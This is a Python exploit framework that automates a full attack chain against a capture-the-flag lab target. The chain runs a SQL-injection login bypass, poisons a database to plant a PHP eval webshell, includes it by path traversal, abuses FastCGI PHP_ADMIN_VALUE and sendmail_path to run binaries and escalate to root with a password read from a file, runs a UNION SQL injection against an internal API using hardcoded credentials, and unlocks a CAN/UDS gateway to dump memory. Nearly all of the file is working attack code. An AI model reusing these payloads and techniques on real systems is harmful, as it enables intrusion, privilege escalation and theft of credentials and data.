#!/usr/bin/env python3
"""cc9.py -- Cypher Creek SQ9 ("Trouble at Cypher Creek") exploit framework.

Merges the as-solved one-off scripts into a single host-side CLI:

    foothold   login SQLi + SQLite/ticket DB poisoning + eval shell + FastCGI bridge
    flag1      SUID /readflag via PHP_ADMIN_VALUE sendmail_path override
    root       pty `su` helper (password read from /entrypoint.sh)
    fleet-*    Fleet Registry access *from inside the target* (WAF body bypass)
    flag2      UNION SQLi in JSON body -> waf_bypass_flags
    route      root route add 10.10.20.0/24 via 10.10.10.2
    flag3      CAN/UDS gateway unlock + ReadMemoryByAddress -> flag

Host-side orchestration lives here; the PHP FastCGI bridge, SU pty helper,
UDS library and CAN job are embedded and uploaded on demand.
"""

import argparse
import base64
import json
import re
import sys
import urllib.parse

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --------------------------------------------------------------------------
# Defaults (override with CLI flags; target IP is per-instance)
# --------------------------------------------------------------------------
DEFAULT_TARGET = "https://<target-ip>"
DEFAULT_FLEET = "http://10.10.10.2:8080"
FLEET_USER = "svc_waf"
FLEET_PASS = "Nx_W@F_Acc3ss!_8832"
SQLI_LOGIN = "' OR 1=1 -- -"
F2_SQL = "' UNION SELECT id, flag, note, 0, '', '' FROM waf_bypass_flags -- "

UPLOAD_DIR = "/var/www/html/uploads"
SHELL_NAME = "cc9_bridge.php"
FCGI_NAME = "cc9_fcgi.php"
RUNNER_NAME = "cc9_runner.php"
TASK_NAME = "cc9_task.php"
SU_NAME = "cc9_su.py"
ROOT_CMD_NAME = "cc9_root_cmd.txt"
ROOT_OUT_NAME = "cc9_root_out.txt"
JOB_NAME = "cc9_job.py"
JOB_OUT_NAME = "cc9_job_out.txt"
FLAG1_OUT = "/tmp/pb_cache/cc9_flag1.out"

# --------------------------------------------------------------------------
# Embedded target-side payloads
# --------------------------------------------------------------------------
WEBSHELL_PHP = "<?php eval($_REQUEST['e'] ?? ''); ?>"

FCGI_PHP_SRC = r'''<?php
function cc_fcgi_call($script, $qs, $padmin) {
    $sock = @fsockopen('127.0.0.1', 9000, $errno, $errstr, 5);
    if (!$sock) return "FCGI_CONNECT_ERR:$errno:$errstr";
    $rid = 1;
    $rec = function($type, $content) use (&$sock, $rid) {
        $len = strlen($content);
        $pad = (8 - ($len % 8)) % 8;
        $hdr = chr(1) . chr($type) . pack('n', $rid) . pack('n', $len) . chr($pad) . chr(0);
        fwrite($sock, $hdr . $content . str_repeat("\0", $pad));
    };
    $rec(1, pack('n', 1) . chr(0) . str_repeat("\0", 5));
    $params = [
        'GATEWAY_INTERFACE' => 'CGI/1.1',
        'SERVER_SOFTWARE' => 'nginx',
        'SERVER_PROTOCOL' => 'HTTP/1.1',
        'REQUEST_METHOD' => 'GET',
        'SCRIPT_FILENAME' => $script,
        'SCRIPT_NAME' => $script,
        'REQUEST_URI' => '/cc9_fcgi',
        'QUERY_STRING' => $qs,
        'DOCUMENT_ROOT' => '/var/www/html',
        'SERVER_NAME' => 'localhost',
        'REMOTE_ADDR' => '127.0.0.1',
        'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
        'CONTENT_LENGTH' => '0',
        'PHP_ADMIN_VALUE' => $padmin,
    ];
    $buf = '';
    foreach ($params as $k => $v) {
        $k = (string)$k; $v = (string)$v;
        $klen = strlen($k); $vlen = strlen($v);
        $buf .= ($klen < 128 ? chr($klen) : pack('N', $klen | 0x80000000));
        $buf .= ($vlen < 128 ? chr($vlen) : pack('N', $vlen | 0x80000000));
        $buf .= $k . $v;
    }
    $rec(4, $buf);
    $rec(4, '');
    $rec(5, '');
    $out = ''; $err = '';
    while (!feof($sock)) {
        $h = fread($sock, 8);
        if ($h === false || strlen($h) < 8) break;
        $a = unpack('Cver/Ctype/nrid/nlen/Cpad/Cres', $h);
        $clen = $a['len']; $pad = $a['pad'];
        $content = '';
        if ($clen > 0) {
            while (strlen($content) < $clen) {
                $chunk = fread($sock, $clen - strlen($content));
                if ($chunk === false || $chunk === '') break;
                $content .= $chunk;
            }
        }
        if ($pad > 0) fread($sock, $pad);
        if ($a['type'] == 6) $out .= $content;
        elseif ($a['type'] == 7) $err .= $content;
        elseif ($a['type'] == 3) break;
    }
    fclose($sock);
    return $out . "\n@@FCGI_ERR@@" . $err;
}
$script = isset($_GET['script']) ? $_GET['script'] : '/var/www/html/uploads/cc9_bridge.php';
$qs = isset($_GET['qs']) ? $_GET['qs'] : '';
$padmin = isset($_GET['padmin']) ? $_GET['padmin'] : 'open_basedir=/';
echo "@@FCGI_B@@" . cc_fcgi_call($script, $qs, $padmin) . "@@FCGI_E@@";
'''

RUNNER_PHP_SRC = '<?php eval(file_get_contents("/var/www/html/uploads/cc9_task.php"));'

SU_PY_SRC = r'''#!/usr/bin/env python3
import os, pty, time, select

PASS = "@@PASS@@"
OUT = "/var/www/html/uploads/cc9_root_out.txt"
CMD_FILE = "/var/www/html/uploads/cc9_root_cmd.txt"

def main():
    try:
        cmd = open(CMD_FILE, "r").read().strip()
    except Exception:
        cmd = ""
    if not cmd:
        cmd = "id"
    out = b""
    try:
        pid, fd = pty.fork()
    except Exception as e:
        open(OUT, "wb").write(("PTYFAIL %r" % (e,)).encode())
        return
    if pid == 0:
        try:
            os.execv("/bin/su", ["/bin/su", "-c", cmd, "root"])
        except Exception:
            os._exit(127)
    sent = False
    status = None
    deadline = time.time() + 30
    while time.time() < deadline:
        r, _, _ = select.select([fd], [], [], 0.25)
        if fd in r:
            try:
                data = os.read(fd, 4096)
            except OSError:
                data = b""
            if data:
                out += data
            else:
                break
        if not sent and (b"Password" in out or b"password" in out):
            time.sleep(0.1)
            try:
                os.write(fd, (PASS + "\n").encode())
            except OSError:
                pass
            sent = True
        try:
            wpid, st = os.waitpid(pid, os.WNOHANG)
            if wpid == pid:
                status = st
                time.sleep(0.2)
                try:
                    while True:
                        d = os.read(fd, 4096)
                        if not d:
                            break
                        out += d
                except OSError:
                    pass
                break
        except ChildProcessError:
            break
    if status is None:
        try:
            wpid, st = os.waitpid(pid, 0)
            status = st
        except ChildProcessError:
            pass
    try:
        os.close(fd)
    except OSError:
        pass
    with open(OUT, "wb") as f:
        f.write(out)
        f.write(("\n===END status=%r sent=%r cmd=%r===\n" % (status, sent, cmd)).encode())

if __name__ == "__main__":
    main()
'''

# UDS-over-CAN-TCP library (ISO-TP framing, reconnect-budget aware pool)
CAN_LIB_SRC = r'''
import socket, time

HOST = "10.10.20.3"
PORT = 29536
LIMIT = 29

class UdsConn:
    def __init__(self):
        self.s = socket.create_connection((HOST, PORT), timeout=5)
        self.s.settimeout(0.05)
        self.buf = b""
        self.reqframes = 0
    def close(self):
        try: self.s.close()
        except Exception: pass
    def send(self, cid, data8, count=True):
        self.s.sendall(cid.to_bytes(4, "big") + data8)
        if count:
            self.reqframes += 1
    def read_frame(self, deadline):
        while True:
            if len(self.buf) >= 12:
                cid = int.from_bytes(self.buf[:4], "big")
                data = self.buf[4:12]
                self.buf = self.buf[12:]
                return cid, data
            if time.time() >= deadline:
                return None
            try:
                d = self.s.recv(4096)
                if not d:
                    return None
                self.buf += d
            except socket.timeout:
                continue
    def request(self, req_id, payload, timeout=0.6):
        n = len(payload)
        if n <= 7:
            self.send(req_id, bytes([n]) + payload + b"\x00" * (7 - n))
        else:
            ff = bytes([0x10 | ((n >> 8) & 0x0F), n & 0xFF]) + payload[:6]
            self.send(req_id, ff)
            deadline = time.time() + timeout
            pre = None
            fc = False
            while time.time() < deadline:
                fr = self.read_frame(deadline)
                if fr is None:
                    break
                cid, d = fr
                if cid != req_id + 8:
                    continue
                if (d[0] >> 4) == 3:
                    fc = True
                    break
                if (d[0] >> 4) == 0:
                    ln = d[0] & 0x0F
                    pre = d[1:1 + ln]
                    break
            if pre is not None:
                return pre
            if not fc:
                return None
            idx = 6
            seq = 1
            while idx < n:
                chunk = payload[idx:idx + 7]
                self.send(req_id, bytes([0x20 | (seq & 0x0F)]) + chunk + b"\x00" * (7 - len(chunk)))
                idx += 7
                seq += 1
                time.sleep(0.005)
        resp_id = req_id + 8
        deadline = time.time() + timeout
        seq = 1
        while time.time() < deadline:
            fr = self.read_frame(deadline)
            if fr is None:
                break
            cid, data = fr
            if cid != resp_id:
                continue
            pci = data[0] >> 4
            if pci == 0:
                ln = data[0] & 0x0F
                resp = data[1:1 + ln]
                if len(resp) >= 3 and resp[0] == 0x7F and resp[2] == 0x78:
                    deadline = time.time() + timeout
                    continue
                return resp
            if pci == 1:
                total = ((data[0] & 0x0F) << 8) | data[1]
                buf = bytearray(data[2:8])
                self.send(req_id, bytes([0x30, 0x00, 0x00, 0, 0, 0, 0, 0]), count=False)
                deadline = time.time() + timeout + total / 4000.0
                while len(buf) < total and time.time() < deadline:
                    fr2 = self.read_frame(deadline)
                    if fr2 is None:
                        break
                    c2, d2 = fr2
                    if c2 != resp_id:
                        continue
                    if (d2[0] >> 4) == 2 and (d2[0] & 0x0F) == (seq & 0x0F):
                        buf += d2[1:8]
                        seq += 1
                return bytes(buf[:total])
        return None

def frames_needed(payload):
    n = len(payload)
    if n <= 7:
        return 1
    return 1 + ((n - 6 + 6) // 7)

class Pool:
    def __init__(self):
        self.c = UdsConn()
        self.reconnects = 0
    def request(self, req_id, payload, timeout=0.6):
        need = frames_needed(payload)
        if self.c.reqframes + need > LIMIT:
            self.c.close()
            self.c = UdsConn()
            self.reconnects += 1
        return self.c.request(req_id, payload, timeout)

NRC = {0x7F:"serviceNotSupportedInActiveSession",0x11:"serviceNotSupported",0x12:"subFunctionNotSupported",0x13:"incorrectMessageLengthOrInvalidFormat",0x22:"conditionsNotCorrect",0x24:"requestSequenceError",0x31:"requestOutOfRange",0x33:"securityAccessDenied",0x35:"invalidKey",0x36:"exceededNumberOfAttempts",0x37:"requiredTimeDelayNotExpired",0x21:"busyRepeatRequest",0x78:"responsePending"}

def nrc_name(nrc):
    return NRC.get(nrc, "nrc_%02x" % nrc)

def desc(resp):
    if not resp:
        return "NO_RESPONSE"
    if resp[0] == 0x7F and len(resp) >= 3:
        return "NEG %02X %s" % (resp[2], nrc_name(resp[2]))
    return "POS(%d)" % len(resp)

def printable(b):
    return "".join(chr(c) if 32 <= c < 127 else "." for c in b)

def unlock_full(pool, ecu, log=None):
    def L(s):
        if log is not None:
            log.append(s)
    L("  10 03 -> " + desc(pool.request(ecu, b"\x10\x03", 0.8)))
    for sub in (0x01, 0x03, 0x05, 0x07):
        r1 = pool.request(ecu, bytes([0x27, sub]), 0.8)
        r2 = pool.request(ecu, bytes([0x27, sub + 1, 0, 0, 0, 0]), 0.8)
        L("  27 %02X/%02X -> %s / %s" % (sub, sub + 1, desc(r1), desc(r2)))
        if r2 and r2[0] == 0x7F and r2[2] in (0x36, 0x37):
            break

def ensure_gateway_ready(pool, ecu=0x7E7, log=None):
    r = pool.request(ecu, b"\x23\x14\x00\x00\x00\x00\x10", 0.8)
    if log is not None:
        log.append("  probe: " + desc(r))
    if r and r[0] == 0x63:
        return r
    if r and r[0] == 0x7F and len(r) >= 3 and r[2] in (0x7F, 0x33):
        unlock_full(pool, ecu, log)
        r = pool.request(ecu, b"\x23\x14\x00\x00\x00\x00\x10", 0.8)
        if log is not None:
            log.append("  post: " + desc(r))
        return r
    return r

def readmem(pool, ecu, addr, size, timeout=1.0):
    if addr <= 0xFF:
        pay = bytes([0x23, 0x14, addr]) + size.to_bytes(4, "big")
    elif addr <= 0xFFFF:
        pay = bytes([0x23, 0x23]) + addr.to_bytes(2, "big") + size.to_bytes(3, "big")
    elif addr <= 0xFFFFFF:
        pay = bytes([0x23, 0x34]) + addr.to_bytes(3, "big") + size.to_bytes(4, "big")
    else:
        pay = bytes([0x23, 0x44]) + addr.to_bytes(4, "big") + size.to_bytes(4, "big")
    return pool.request(ecu, pay, timeout)
'''

# Full chain: reset, extended session, SecurityAccess 27 01/02 .. 3F/40
# (gateway accepts any key at every level), then ALFID 0x44 reads at 0x1000/0x2000.
CAN_JOB_SRC = r'''
OUT = "/var/www/html/uploads/cc9_job_out.txt"
lines = []

def L(s):
    lines.append(str(s))

def W():
    open(OUT, "w").write("\n".join(lines) + "\n")

try:
    pool = Pool()
    gw = 0x7E7
    L("reset 11 01 -> " + desc(pool.request(gw, b"\x11\x01", 0.8)))
    time.sleep(0.5)
    L("session 10 03 -> " + desc(pool.request(gw, b"\x10\x03", 0.8)))
    sub = 0x01
    while sub <= 0x3F:
        r1 = pool.request(gw, bytes([0x27, sub]), 0.8)
        if r1 and r1[0] == 0x67 and len(r1) >= 6:
            r2 = pool.request(gw, bytes([0x27, sub + 1, 0, 0, 0, 0]), 0.8)
            if not (r2 and r2[0] == 0x67):
                L("unlock stopped %02X %s" % (sub, desc(r2)))
                break
        else:
            L("seed fail %02X %s" % (sub, desc(r1)))
            break
        sub += 2
    L("unlocked through %02X" % (sub - 2))

    def rd44(addr, size):
        pay = b"\x23\x44" + addr.to_bytes(4, "big") + size.to_bytes(4, "big")
        return pool.request(gw, pay, 1.5)

    for addr, size in [(0x1000, 0x40), (0x2000, 0x40), (0x2000, 0x100), (0x3000, 0x40)]:
        r = rd44(addr, size)
        if r and r[0] == 0x63:
            data = r[1:]
            L("READ %04X size %X -> %d bytes" % (addr, size, len(data)))
            L("  hex: " + data.hex())
            L("  txt: " + "".join(chr(c) if 32 <= c < 127 else "." for c in data))
        else:
            L("READ %04X size %X -> %s" % (addr, size, desc(r)))
except Exception:
    import traceback
    L("FATAL:\n" + traceback.format_exc())

L("DONE")
W()
'''

# --------------------------------------------------------------------------
# Helpers
# --------------------------------------------------------------------------
def extract_flag(text):
    m = re.search(r"THM\{[A-Za-z0-9_]+\}", text or "")
    return m.group(0) if m else None


def php_q(s):
    """A JSON string is a valid PHP double-quoted literal for our ASCII inputs."""
    return json.dumps(s)


def strip_php_tags(code):
    code = code.strip()
    if code.startswith("<?php"):
        code = code[5:]
    if code.rstrip().endswith("?>"):
        code = code.rstrip()[:-2]
    return code


class PeakBoard:
    def __init__(self, target=DEFAULT_TARGET, fleet_url=DEFAULT_FLEET, root_pass=""):
        self.target = target.rstrip("/")
        self.fleet_url = fleet_url.rstrip("/")
        self.root_pass = root_pass or ""
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers.update({"User-Agent": "Mozilla/5.0 cc9/1.0"})
        self._ob_ready = False
        self._fleet_logged = False

    # ---- transport: PeakBoard login + eval webshell ----------------------
    def login(self):
        r = self.s.post(
            self.target + "/login.php",
            data={"username": SQLI_LOGIN, "password": "x"},
            timeout=20,
            allow_redirects=False,
        )
        if r.status_code not in (200, 302):
            raise RuntimeError("PeakBoard login SQLi failed: HTTP %d" % r.status_code)
        return r.status_code

    def evalphp(self, code, timeout=120):
        r = self.s.post(
            self.target + "/export.php",
            params={"template": "../../uploads/" + SHELL_NAME},
            data={"e": code},
            timeout=timeout,
        )
        if r.status_code != 200:
            raise RuntimeError("eval shell HTTP %d" % r.status_code)
        return r.text

    def eval_capture(self, code, timeout=120):
        code = strip_php_tags(code)
        wrapped = (
            'echo "@@CC9_EVAL_BEGIN@@";\n'
            + code
            + '\n;echo "@@CC9_EVAL_END@@";'
        )
        text = self.evalphp(wrapped, timeout=timeout)
        m = re.search(r"@@CC9_EVAL_BEGIN@@(.*?)@@CC9_EVAL_END@@", text, re.S)
        if not m:
            raise RuntimeError("eval marker not found; tail=%r" % text[-400:])
        return m.group(1)

    def upload(self, remote, blob):
        if isinstance(blob, str):
            blob = blob.encode()
        b64 = base64.b64encode(blob).decode()
        code = "file_put_contents(%s, base64_decode('%s')); echo 'CC9_UP='.filesize(%s);" % (
            php_q(remote),
            b64,
            php_q(remote),
        )
        text = self.evalphp(code, timeout=120)
        m = re.search(r"CC9_UP=(\d+)", text)
        if not m:
            raise RuntimeError("upload of %s failed" % remote)
        return int(m.group(1))

    # ---- FastCGI bridge to php-fpm on 127.0.0.1:9000 ---------------------
    def ensure_ob(self):
        if self._ob_ready:
            return
        self.upload(UPLOAD_DIR + "/" + FCGI_NAME, FCGI_PHP_SRC)
        self.upload(UPLOAD_DIR + "/" + RUNNER_NAME, RUNNER_PHP_SRC)
        self._ob_ready = True

    def ob_setup(self):
        self._ob_ready = False
        self.ensure_ob()

    def fcgi(self, script, qs="", padmin="open_basedir=/", timeout=90):
        r = self.s.get(
            self.target + "/export.php",
            params={
                "template": "../../uploads/" + FCGI_NAME,
                "script": script,
                "qs": qs,
                "padmin": padmin,
            },
            timeout=timeout,
        )
        t = r.content.decode("latin1", "replace")
        m = re.search(r"@@FCGI_B@@(.*?)@@FCGI_E@@", t, re.S)
        if not m:
            raise RuntimeError(
                "FastCGI bridge produced no markers (HTTP %d): %r"
                % (r.status_code, t[-300:])
            )
        return m.group(1)

    def ob_run(self, code, padmin="open_basedir=/", timeout=90):
        self.ensure_ob()
        self.upload(UPLOAD_DIR + "/" + TASK_NAME, code)
        out = self.fcgi(UPLOAD_DIR + "/" + RUNNER_NAME, "", padmin, timeout)
        m = re.match(r"^(?:[A-Za-z0-9\-]+: [^\r\n]*\r\n)*\r\n", out)
        if m:
            out = out[m.end():]
        return out.split("\n@@FCGI_ERR@@", 1)[0]

    def read_remote_bytes(self, path, timeout=30):
        code = (
            'echo "@@CC9_B64_B@@"; echo base64_encode(@file_get_contents(%s)); '
            'echo "@@CC9_B64_E@@";' % php_q(path)
        )
        out = self.ob_run(code, padmin="open_basedir=/", timeout=timeout)
        m = re.search(r"@@CC9_B64_B@@(.*?)@@CC9_B64_E@@", out, re.S)
        if not m:
            raise RuntimeError("read of %s failed: %r" % (path, out[-300:]))
        return base64.b64decode(m.group(1))

    def read_remote(self, path, timeout=30):
        return self.read_remote_bytes(path, timeout).decode("utf-8", "replace")

    # ---- stage 1: foothold + root ----------------------------------------
    def foothold(self):
        b64 = base64.b64encode(WEBSHELL_PHP.encode()).decode()
        tgt = UPLOAD_DIR + "/" + SHELL_NAME
        payload = "<?php file_put_contents(%s, base64_decode('%s')); ?>" % (
            php_q(tgt),
            b64,
        )
        r = self.s.post(
            self.target + "/tickets.php",
            data={
                "subject": "cc9 sync note",
                "description": "cc9 sync note",
                "priority": payload,
            },
            timeout=30,
            allow_redirects=False,
        )
        if r.status_code not in (200, 302):
            raise RuntimeError("ticket insert failed: HTTP %d" % r.status_code)
        # Include the SQLite database through export.php -> stored PHP executes
        self.s.get(
            self.target + "/export.php",
            params={"template": "../../data/peakboard.db"},
            timeout=90,
        )
        probe = self.evalphp('echo "CC9_SHELL_OK";', timeout=20)
        if "CC9_SHELL_OK" not in probe:
            raise RuntimeError("webshell probe failed after DB poison")
        self.ensure_ob()
        out = self.ob_run(
            'echo "CC9_OB_OK ".ini_get("open_basedir");',
            padmin="open_basedir=/",
            timeout=30,
        )
        if "CC9_OB_OK" not in out:
            raise RuntimeError("FastCGI probe failed: %r" % out[-200:])
        return out.strip()

    def flag1(self):
        padmin = (
            "open_basedir=/\nmax_execution_time=30\n"
            "sendmail_path=/readflag > " + FLAG1_OUT
        )
        self.ob_run(
            '$ok=@mail("a@b.c","s","m"); echo "CC9_MAIL=$ok";',
            padmin=padmin,
            timeout=45,
        )
        out = self.read_remote(FLAG1_OUT)
        flag = extract_flag(out)
        if not flag:
            raise RuntimeError("Flag 1 not found in /readflag output: %r" % out[:200])
        return flag

    def discover_root_pass(self):
        txt = self.read_remote("/entrypoint.sh")
        m = re.search(r"""echo\s+["']root:([^"']+)["']\s*\|\s*chpasswd""", txt)
        if not m:
            raise RuntimeError("root password not found in /entrypoint.sh; use --root-pass")
        return m.group(1)

    def root_run(self, cmd, timeout=45):
        if not self.root_pass:
            self.root_pass = self.discover_root_pass()
        su_src = SU_PY_SRC.replace('PASS = "@@PASS@@"', "PASS = %r" % self.root_pass)
        self.upload(UPLOAD_DIR + "/" + SU_NAME, su_src)
        self.upload(UPLOAD_DIR + "/" + ROOT_CMD_NAME, cmd)
        padmin = (
            "open_basedir=/\nmax_execution_time=%d\n"
            "sendmail_path=/usr/bin/python3 %s/%s" % (timeout, UPLOAD_DIR, SU_NAME)
        )
        self.ob_run(
            '$ok=@mail("a@b.c","s","m"); echo "CC9_MAIL=$ok";',
            padmin=padmin,
            timeout=timeout + 15,
        )
        return self.read_remote(UPLOAD_DIR + "/" + ROOT_OUT_NAME)

    # ---- stage 2: Fleet Registry via PHP curl inside the target ----------
    def _fleet_call(self, method, path, data=None, ctype=None, clear_cookies=False):
        url = self.fleet_url + path

        def b64(s):
            return base64.b64encode(s.encode()).decode()

        tpl = r'''
$url = base64_decode("@@URL@@");
$method = base64_decode("@@METHOD@@");
$has_body = @@HAS_BODY@@;
$body = $has_body ? base64_decode("@@BODY@@") : null;
$ctype = base64_decode("@@CTYPE@@");
if (@@CLEAR@@) { @unlink("/tmp/cc9_fleet.cookies"); }
$ch = curl_init($url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $method);
curl_setopt($ch, CURLOPT_TIMEOUT, 15);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, false);
curl_setopt($ch, CURLOPT_COOKIEJAR, "/tmp/cc9_fleet.cookies");
curl_setopt($ch, CURLOPT_COOKIEFILE, "/tmp/cc9_fleet.cookies");
if ($ctype !== "") { curl_setopt($ch, CURLOPT_HTTPHEADER, array("Content-Type: " . $ctype)); }
if ($has_body) { curl_setopt($ch, CURLOPT_POSTFIELDS, $body); }
$out = curl_exec($ch);
$status = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);
echo "CC9_HTTP=$status\n";
echo $out;
'''
        php = (
            tpl.replace("@@URL@@", b64(url))
            .replace("@@METHOD@@", b64(method))
            .replace("@@HAS_BODY@@", "true" if data is not None else "false")
            .replace("@@BODY@@", b64(data) if data is not None else "")
            .replace("@@CTYPE@@", b64(ctype) if ctype else "")
            .replace("@@CLEAR@@", "true" if clear_cookies else "false")
        )
        out = self.ob_run(php, padmin="open_basedir=/", timeout=30)
        m = re.match(r"CC9_HTTP=(\d+)\r?\n", out)
        if not m:
            raise RuntimeError("unexpected Fleet response: %r" % out[:300])
        return int(m.group(1)), out[m.end():]

    def fleet_login(self):
        form = urllib.parse.urlencode({"username": FLEET_USER, "password": FLEET_PASS})
        st, body = self._fleet_call(
            "POST",
            "/login",
            data=form,
            ctype="application/x-www-form-urlencoded",
            clear_cookies=True,
        )
        if st not in (200, 302):
            raise RuntimeError("Fleet login failed: HTTP %d %r" % (st, body[:300]))
        self._fleet_logged = True
        return st, body

    def ensure_fleet_login(self):
        if not self._fleet_logged:
            self.fleet_login()

    def fleet_recon(self):
        self.ensure_fleet_login()
        result = {}
        for path in ("/api/devices?q=", "/api/diagnostics?service="):
            result[path] = self._fleet_call("GET", path)
        return result

    def fleet_sqli(self, sql):
        self.ensure_fleet_login()
        return self._fleet_call(
            "POST",
            "/api/diagnostics",
            data=json.dumps({"service": sql}),
            ctype="application/json",
        )

    def flag2(self):
        st, body = self.fleet_sqli(F2_SQL)
        flag = extract_flag(body)
        if not flag:
            raise RuntimeError("Flag 2 not found (HTTP %d): %r" % (st, body[:400]))
        return flag, body

    # ---- stage 3: route + CAN/UDS ----------------------------------------
    def route(self):
        out = self.root_run(
            "id; ip route replace 10.10.20.0/24 via 10.10.10.2 dev eth0; "
            "ip route get 10.10.20.3 2>&1 | head -2"
        )
        if "10.10.20.3" not in out:
            raise RuntimeError("route setup failed: %r" % out[:400])
        return out

    def run_target_python(self, py_code, timeout=120):
        self.upload(UPLOAD_DIR + "/" + JOB_NAME, py_code)
        self.evalphp(
            'file_put_contents(%s, "");' % php_q(UPLOAD_DIR + "/" + JOB_OUT_NAME),
            timeout=20,
        )
        padmin = (
            "open_basedir=/\nmax_execution_time=%d\n"
            "sendmail_path=/usr/bin/python3 %s/%s" % (timeout, UPLOAD_DIR, JOB_NAME)
        )
        self.ob_run(
            '$ok=@mail("a@b.c","s","m"); echo "CC9_MAIL=$ok";',
            padmin=padmin,
            timeout=timeout + 15,
        )
        return self.read_remote(UPLOAD_DIR + "/" + JOB_OUT_NAME)

    def flag3(self):
        out = self.run_target_python(CAN_LIB_SRC + "\n" + CAN_JOB_SRC, timeout=120)
        flag = extract_flag(out)
        if not flag:
            raise RuntimeError("Flag 3 not found in CAN output: %r" % out[:500])
        return flag, out


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------
def read_code(args):
    if getattr(args, "code", None) is not None:
        return args.code
    if getattr(args, "file", None):
        with open(args.file, "r", encoding="utf-8") as f:
            return f.read()
    return sys.stdin.read()


def make_pb(args, do_login=True):
    pb = PeakBoard(args.target, args.fleet, args.root_pass or "")
    if do_login:
        pb.login()
    return pb


def main():
    ap = argparse.ArgumentParser(
        prog="cc9.py",
        description="Cypher Creek SQ9 exploit framework (PeakBoard -> Fleet -> CAN/UDS)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  cc9.py --target https://<target-ip> foothold\n"
            "  cc9.py --target https://<target-ip> flag1\n"
            "  cc9.py --target https://<target-ip> root --cmd 'id'\n"
            "  cc9.py --target https://<target-ip> fleet-recon\n"
            "  cc9.py --target https://<target-ip> flag2\n"
            "  cc9.py --target https://<target-ip> flag3\n"
            "  cc9.py --target https://<target-ip> all\n"
        ),
    )
    ap.add_argument("--target", default=DEFAULT_TARGET, help="PeakBoard base URL")
    ap.add_argument("--fleet", default=DEFAULT_FLEET, help="Fleet Registry base URL (seen from target)")
    ap.add_argument("--root-pass", default="", help="root password (default: auto-read /entrypoint.sh)")
    sub = ap.add_subparsers(dest="cmd", required=True)

    sub.add_parser("foothold", help="SQLi login -> DB poison -> eval shell -> FastCGI bridge")
    sub.add_parser("flag1", help="read Flag 1 through SUID /readflag")
    sub.add_parser("fleet-recon", help="login to Fleet Registry and list devices/services")
    sp = sub.add_parser("fleet-sqli", help="send a union SQLi through POST /api/diagnostics JSON")
    sp.add_argument("--sql", required=True)
    sub.add_parser("flag2", help="union SQLi -> waf_bypass_flags")
    sub.add_parser("all", help="run all stages and print all three flags")

    sp = sub.add_parser("root", help="execute a command as root via the pty su helper")
    sp.add_argument("--cmd", dest="root_cmd", required=True)
    sp.add_argument("--timeout", type=int, default=45)

    sp = sub.add_parser("flag3", help="unlock CAN/UDS gateway and read Flag 3 at 0x2000")
    sp.add_argument("--skip-route", action="store_true", help="do not re-add the route first")

    sp = sub.add_parser("eval", help="run PHP code through the eval webshell")
    sp.add_argument("--code")
    sp.add_argument("--file")

    sp = sub.add_parser("ob", help="run PHP code through FastCGI with open_basedir=/")
    sp.add_argument("--code")
    sp.add_argument("--file")
    sp.add_argument("--padmin", default="open_basedir=/")

    sp = sub.add_parser("upload", help="upload a local file into the target uploads dir")
    sp.add_argument("local")
    sp.add_argument("remote")

    sp = sub.add_parser("fetch", help="read a file from the target via open_basedir=/")
    sp.add_argument("remote")
    sp.add_argument("--out")

    args = ap.parse_args()

    pb = make_pb(args)

    if args.cmd == "foothold":
        out = pb.foothold()
        print("[+] foothold OK: %s" % out.strip())
    elif args.cmd == "flag1":
        print("[+] Flag 1: %s" % pb.flag1())
    elif args.cmd == "eval":
        out = pb.eval_capture(read_code(args))
        sys.stdout.write(out)
        if not out.endswith("\n"):
            print()
    elif args.cmd == "ob":
        out = pb.ob_run(strip_php_tags(read_code(args)), padmin=args.padmin, timeout=120)
        sys.stdout.write(out)
        if not out.endswith("\n"):
            print()
    elif args.cmd == "upload":
        with open(args.local, "rb") as f:
            data = f.read()
        n = pb.upload(args.remote, data)
        print("[+] uploaded %s -> %s (%d bytes)" % (args.local, args.remote, n))
    elif args.cmd == "fetch":
        data = pb.read_remote_bytes(args.remote)
        if args.out:
            with open(args.out, "wb") as f:
                f.write(data)
            print("[+] wrote %d bytes to %s" % (len(data), args.out))
        else:
            sys.stdout.buffer.write(data)
    elif args.cmd == "root":
        out = pb.root_run(args.root_cmd, timeout=args.timeout)
        sys.stdout.write(out)
        if not out.endswith("\n"):
            print()
    elif args.cmd == "fleet-recon":
        res = pb.fleet_recon()
        for path, (st, body) in res.items():
            print("=== GET %s -> HTTP %d" % (path, st))
            print(body)
    elif args.cmd == "fleet-sqli":
        st, body = pb.fleet_sqli(args.sql)
        print("=== POST /api/diagnostics -> HTTP %d" % st)
        print(body)
    elif args.cmd == "flag2":
        flag, body = pb.flag2()
        print("[*] raw: %s" % body.strip())
        print("[+] Flag 2: %s" % flag)
    elif args.cmd == "flag3":
        if not args.skip_route:
            pb.route()
            print("[*] route OK: 10.10.20.0/24 via 10.10.10.2")
        flag, out = pb.flag3()
        sys.stdout.write(out)
        if not out.endswith("\n"):
            print()
        print("[+] Flag 3: %s" % flag)
    elif args.cmd == "all":
        print("[*] PeakBoard login SQLi OK, planting shell ...")
        print("[+] foothold: %s" % pb.foothold())
        f1 = pb.flag1()
        print("[+] Flag 1: %s" % f1)
        print("[*] checking root ...")
        r = pb.root_run("id")
        if "uid=0(root)" not in r:
            raise SystemExit("root escalation failed: %r" % r[:300])
        print("[+] root OK: %s" % [ln for ln in r.splitlines() if "uid=0" in ln][0])
        st, body = pb.fleet_login()
        print("[+] Fleet login: HTTP %d" % st)
        f2, f2raw = pb.flag2()
        print("[+] Flag 2: %s" % f2)
        pb.route()
        print("[+] route OK: 10.10.20.0/24 via 10.10.10.2")
        f3, canout = pb.flag3()
        print("[+] Flag 3: %s" % f3)
        print()
        print("F1: " + f1)
        print("F2: " + f2)
        print("F3: " + f3)


if __name__ == "__main__":
    main()
